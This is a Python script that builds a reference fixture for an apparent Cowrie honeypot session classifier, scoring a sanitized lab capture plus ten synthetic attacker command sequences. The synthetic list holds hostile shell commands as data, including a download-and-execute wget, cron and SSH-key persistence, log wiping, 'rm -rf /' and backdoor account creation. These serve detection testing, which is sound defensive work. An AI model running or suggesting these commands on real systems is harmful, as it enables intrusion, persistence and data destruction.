"""Build the non-TEST real-model reference fixture (audit F-25, D-183). Run with .venv-ml:

    ./.venv-ml/bin/python scripts/remediation/build_lab_reference.py

Inputs: ONLY the sanitized Phase 5/6 lab capture (tests/fixtures/cowrie/phase5_6_sanitized.jsonl) and a fixed list
of synthetic command sequences written here. Nothing from models/data, the Phase 10 splits or any TEST-derived file
is read (owner rule, D-150). Output: tests/fixtures/model/lab_reference.jsonl - one line per input with the
section0-v1 text, the pinned model version and the seven scores; tests/integration/test_lab_reference_real.py
re-checks them against the real checkpoint in every .venv-ml regression run.
"""
from __future__ import annotations

import json
import sys
import tempfile
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT))

from ai_core.classifier.loader import ClassifierConfig, SessionClassifier  # noqa: E402
from ai_core.normalizer.follower import LogFollower  # noqa: E402
from ai_core.persistence import connect, init_schema  # noqa: E402
from ai_core.sessions.fullsession import build_full_session  # noqa: E402

OUT = ROOT / "tests/fixtures/model/lab_reference.jsonl"
SYNTHETIC = [
    ["uname -a", "cat /proc/cpuinfo", "free -m", "whoami"],
    ["cd /tmp", "wget http://198.51.100.7/x.sh", "chmod +x x.sh", "./x.sh"],
    ["crontab -l", "echo '* * * * * /tmp/x' | crontab -", "crontab -l"],
    ["cat ~/.ssh/authorized_keys", "echo ssh-rsa AAAA > ~/.ssh/authorized_keys", "chattr +i ~/.ssh/authorized_keys"],
    ["history -c", "rm -rf /var/log/*", "unset HISTFILE"],
    ["ls -la", "pwd", "exit"],
    ["busybox", "cat /bin/busybox", "dd bs=52 count=1 if=.s", "/bin/busybox ECCHI"],
    ["passwd root", "useradd -m admin", "echo admin:pass | chpasswd"],
    ["nproc", "lscpu", "uptime", "w", "last", "dmesg"],
    ["rm -rf /", "kill -9 -1", "shutdown -h now"],
]


def lab_sessions():
    with tempfile.TemporaryDirectory() as d:
        conn = connect(Path(d) / "lab.sqlite3")
        init_schema(conn)
        log = Path(d) / "cowrie.json"
        log.write_bytes((ROOT / "tests/fixtures/cowrie/phase5_6_sanitized.jsonl").read_bytes())
        LogFollower(conn, log).replay()
        rows = conn.execute("SELECT session_id, full_session FROM sessions WHERE full_session != '' ORDER BY session_id")
        return [(f"lab:{r[0]}", r[1]) for r in rows]


def main() -> int:
    clf = SessionClassifier.load(ClassifierConfig.from_env())
    items = lab_sessions() + [(f"synthetic:{i:02d}", build_full_session(cmds)) for i, cmds in enumerate(SYNTHETIC)]
    lines = []
    for key, text in items:
        p = clf.predict(text)
        lines.append(json.dumps({"id": key, "text": text, "model_version": p.model_version,
                                 "scores": {k: round(v, 7) for k, v in p.scores.items()},
                                 "predicted_labels": list(p.predicted_labels), "token_count": p.token_count,
                                 "truncated": p.truncated}, sort_keys=True))
    OUT.parent.mkdir(parents=True, exist_ok=True)
    OUT.write_text("\n".join(lines) + "\n")
    print(f"{OUT.relative_to(ROOT)}: {len(lines)} references, model {lines and json.loads(lines[0])['model_version']}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
